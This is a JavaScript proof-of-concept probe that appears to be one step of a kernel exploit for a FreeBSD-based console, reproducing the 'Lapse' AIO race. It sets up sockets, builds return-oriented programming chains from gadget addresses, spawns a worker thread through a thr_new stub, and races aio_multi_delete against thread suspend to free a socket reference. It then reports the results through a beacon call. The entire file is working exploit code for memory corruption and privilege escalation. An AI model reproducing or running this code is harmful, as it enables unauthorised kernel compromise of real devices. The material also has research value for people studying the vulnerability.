// probe195 — signal-aligned suspend: worker writes a byte right before delete.
//
// Adds the Lapse race's worker to the validated Stage 1 setup:
//   round 0: socketpair(release) + listen socket
//   round 1: build worker chain; bind / getsockname / listen
//   round 2: client socket
//   round 3: connect / accept / SO_LINGER
//   round 4: aio_submit(MULTI_READ) / cancel / poll / close(client); thr_new
//   round 5: write(release) / sched_yield / suspend / poll(req_addr) /
//            TCP_INFO / resume
//
// Worker: read(release) -> aio_multi_delete(ids[1], 1, del_errs+4) -> done=1
//         -> thr_exit(0)
//
// Expected: del=0x0 (worker delete succeeded), poll=0x80020003 (ESRCH),
// tcp_state != 4 (the delete dropped the socket ref and the linger RST
// landed), done=0x1, sus=0x0, res=0x0.
const p195_SYS_SOCKET = 0x61;
const p195_SYS_SOCKETPAIR = 0x87;
const p195_SYS_BIND = 0x68;
const p195_SYS_CONNECT = 0x62;
const p195_SYS_ACCEPT = 0x1e;
const p195_SYS_LISTEN = 0x6a;
const p195_SYS_GETSOCKNAME = 0x20;
const p195_SYS_SETSOCKOPT = 0x69;
const p195_SYS_GETSOCKOPT = 0x76;
const p195_SYS_CLOSE = 6;
const p195_SYS_READ = 0x3;
const p195_SYS_WRITE = 0x4;
const p195_SYS_NANOSLEEP = 0xf0;
const p195_SYS_THR_EXIT = 0x1af;
const p195_SYS_SUSPEND = 0x278;
const p195_SYS_RESUME = 0x279;
const p195_SYS_SCHED_YIELD = 0x14b;
const p195_SYS_AIO_SUBMIT = 0x29d;
const p195_SYS_AIO_CANCEL = 0x29a;
const p195_SYS_AIO_POLL = 0x298;
const p195_SYS_AIO_DELETE = 0x296;
const p195_AF_INET = 2;
const p195_AF_UNIX = 1;
const p195_SOCK_STREAM = 1;
const p195_SOL_SOCKET = 0xffff;
const p195_SO_LINGER = 0x80;
const p195_IPPROTO_TCP = 6;
const p195_TCP_INFO = 0x20;
const p195_AIO_MULTI_READ = 0x1001;
const p195_THR_NEW_STUB = 0x1d470;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p195_server = 0;
let p195_linger = 0;
let p195_reqs = 0;
let p195_ids = 0;
let p195_errors = 0;
let p195_info = 0;
let p195_info_len = 0;
let p195_addr_len = 0;
let p195_release = 0;
let p195_signal = 0;
let p195_del_errs = 0;
let p195_poll_err = 0;
let p195_done = 0;
let p195_ctid = 0;
let p195_ptid = 0;
let p195_param = 0;
let p195_tstack = 0;
let p195_tls = 0;
let p195_sus = 0;
let p195_res = 0;
let p195_listen = 0;
let p195_client = 0;
let p195_conn = 0;
let p195_ts20 = 0;
let p195_src = 0;

function p195_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p195_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p195_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function p195_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p195_tid_call(T, syscall, dst) {
  return [
    T.pop_rdi, p195_ctid,
    T.mov_rax_ptr_rdi, T.mov_rdi_rax,
    T.pop_rax, syscall,
    T.syscall_wrapper,
    T.pop_rdi, dst, T.store_rax,
  ];
}

function poc_prepare() {
  p195_server = malloc(16);
  p195_linger = malloc(8);
  p195_reqs = malloc(0x28 * 3);
  p195_ids = malloc(4 * 3);
  p195_errors = malloc(4 * 3);
  p195_info = malloc(0x100);
  p195_info_len = malloc(4);
  p195_addr_len = malloc(4);
  p195_release = malloc(8);
  p195_signal = malloc(8);
  p195_del_errs = malloc(0x10);
  p195_poll_err = malloc(4);
  p195_done = malloc(8);
  p195_ctid = malloc(8);
  p195_ptid = malloc(8);
  p195_param = malloc(0x68);
  p195_tstack = malloc(0x800);
  p195_tls = malloc(0x1000);
  p195_sus = malloc(8);
  p195_res = malloc(8);
  p195_ts20 = malloc(0x10);
  p195_src = malloc(8);

  write8(p195_server, 0);
  write8(p195_server + 1, p195_AF_INET);
  write16(p195_server + 2, 0);
  write32(p195_server + 4, 0x0100007f);
  write32(p195_linger, 1);
  write32(p195_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write64(p195_reqs + i * 0x28 + 0x08, 1); // nbytes = 1 (blocking read)
    write64(p195_reqs + i * 0x28 + 0x10, p195_info); // buf
    write32(p195_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p195_ids + i * 4, 0);
    write32(p195_errors + i * 4, 0);
  }
  for (let i = 0; i < 0x100; i++) write8(p195_info + i, 0);
  write32(p195_info_len, 0x100);
  write32(p195_addr_len, 16);
  write64(p195_release, 0);
  write64(p195_signal, 0);
  write64(p195_del_errs, 0);
  write32(p195_poll_err, 0);
  write64(p195_done, 0);
  write64(p195_ctid, 0);
  write64(p195_ptid, 0);
  write64(p195_sus, 0);
  write64(p195_res, 0);
  write64(p195_ts20, 0);
  write64(p195_ts20 + 8, 20000000);
  write8(p195_src, 0x41);

  globalThis.PROBE_OUTPUTS = [];
}

function p195_build_worker(T, read_fd, signal_fd) {
  const H = p195_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  // read(read_fd, info, 1)  (blocks until the main writes)
  pair(T.pop_rax, p195_SYS_READ);
  pair(T.pop_rdi, read_fd);
  pair(T.pop_rsi, p195_info);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // write(signal_fd, src, 1) — tell the main we are about to delete
  pair(T.pop_rax, p195_SYS_WRITE);
  pair(T.pop_rdi, signal_fd);
  pair(T.pop_rsi, p195_src);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // aio_multi_delete(ids, 1, del_errs+4) — worker's first delete of ids[0]
  pair(T.pop_rax, p195_SYS_AIO_DELETE);
  pair(T.pop_rdi, p195_ids);
  pair(T.pop_rsi, 1);
  pair(T.pop_rdx, p195_del_errs + 4);
  q(T.syscall_wrapper);
  // done = 1
  pair(T.pop_rax, 1);
  pair(T.pop_rdi, p195_done);
  q(T.store_rax);
  // thr_exit(0)
  pair(T.pop_rax, p195_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p195_param + i, 0);
  write64(p195_param + 0x00, T.pop_rax);
  write64(p195_param + 0x08, 0);
  write64(p195_param + 0x10, p195_tstack);
  write64(p195_param + 0x18, 0x400);
  write64(p195_param + 0x20, p195_tls);
  write64(p195_param + 0x28, 0);
  write64(p195_param + 0x30, p195_ctid);
  write64(p195_param + 0x38, p195_ptid);
  write32(p195_param + 0x40, 0);
  write64(p195_param + 0x48, 0);
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const base = native_context.stage.backing;

  if (round === 0) {
    return [
      { rax: p195_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p195_AF_UNIX, p195_SOCK_STREAM, 0, p195_release], tag: 'release_pair' },
      { rax: p195_SYS_SOCKET, address: T.syscall_wrapper, args: [p195_AF_INET, p195_SOCK_STREAM, 0], tag: 'listen_sock' },
      { rax: p195_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p195_AF_UNIX, p195_SOCK_STREAM, 0, p195_signal], tag: 'signal_pair' },
    ];
  }

  if (round === 1) {
    p195_listen = p195_prev(2);
    const read_fd = stage_view.getUint32(p195_release - base, true);
    const signal_fd = stage_view.getUint32(p195_signal - base + 4, true);
    p195_build_worker(T, read_fd, signal_fd);
    return [
      { rax: p195_SYS_BIND, address: T.syscall_wrapper, args: [p195_listen, p195_server, 16], tag: 'bind' },
      { rax: p195_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p195_listen, p195_server, p195_addr_len], tag: 'getsockname' },
      { rax: p195_SYS_LISTEN, address: T.syscall_wrapper, args: [p195_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p195_SYS_SOCKET, address: T.syscall_wrapper, args: [p195_AF_INET, p195_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p195_client = p195_prev(1);
    return [
      { rax: p195_SYS_CONNECT, address: T.syscall_wrapper, args: [p195_client, p195_server, 16], tag: 'connect' },
      { rax: p195_SYS_ACCEPT, address: T.syscall_wrapper, args: [p195_listen, 0, 0], tag: 'accept' },
      { rax: p195_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p195_client, p195_SOL_SOCKET, p195_SO_LINGER, p195_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p195_conn = p195_prev(2);
    write32(p195_reqs + 2 * 0x28 + 0x20, p195_client);
    return [
      { rax: p195_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p195_AIO_MULTI_READ, p195_reqs, 3, 3, p195_ids], tag: 'aio_submit' },
      { rax: p195_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p195_ids, 3, p195_errors], tag: 'aio_cancel' },
      { rax: p195_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p195_ts20, 0], tag: 'cancel_settle' },
      { rax: p195_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p195_ids, 3, p195_errors], tag: 'aio_poll' },
      { rax: p195_SYS_CLOSE, address: T.syscall_wrapper, args: [p195_client], tag: 'close_client' },
      { address: Number(T.errno_fn) - OFFSETS.lk_errno + p195_THR_NEW_STUB, args: [p195_param, 0x68], tag: 'thr_new' },
      { rax: p195_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p195_ts20, 0], tag: 'warmup20' },
    ];
  }

  const write_fd = stage_view.getUint32(p195_release - base + 4, true);
  const signal_read_fd = stage_view.getUint32(p195_signal - base, true);
  write32(p195_info_len, 0x100);
  write32(p195_poll_err, 0);
  return [
    { rax: p195_SYS_WRITE, address: T.syscall_wrapper, args: [write_fd, p195_src, 1], tag: 'release' },
    { rax: p195_SYS_READ, address: T.syscall_wrapper, args: [signal_read_fd, p195_info, 1], tag: 'signal_wait' },
    { raw: p195_tid_call(T, p195_SYS_SUSPEND, p195_sus), tag: 'suspend' },
    { rax: p195_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p195_ts20, 0], tag: 'settle20' },
    { rax: p195_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p195_ids, 1, p195_poll_err], tag: 'poll_req' },
    { rax: p195_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p195_conn, p195_IPPROTO_TCP, p195_TCP_INFO, p195_info, p195_info_len], tag: 'tcp_info' },
    { rax: p195_SYS_AIO_DELETE, address: T.syscall_wrapper, args: [p195_ids, 1, p195_del_errs], tag: 'main_delete' },
    { raw: p195_tid_call(T, p195_SYS_RESUME, p195_res), tag: 'resume' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P195',
    `listen=${p195_listen}|client=${p195_client}|conn=${p195_conn}|ids=${p195_u32(p195_ids).toString(16)},${p195_u32(p195_ids + 4).toString(16)},${p195_u32(p195_ids + 8).toString(16)}|errs=${p195_u32(p195_errors).toString(16)},${p195_u32(p195_errors + 4).toString(16)},${p195_u32(p195_errors + 8).toString(16)}|del=0x${p195_u32(p195_del_errs).toString(16)},0x${p195_u32(p195_del_errs + 4).toString(16)}|poll=0x${p195_u32(p195_poll_err).toString(16)}|tcp_state=${p195_u32(p195_info)}|done=0x${p195_u64(p195_done).toString(16)}|sus=0x${p195_u64(p195_sus).toString(16)}|res=0x${p195_u64(p195_res).toString(16)}`,
  );
}
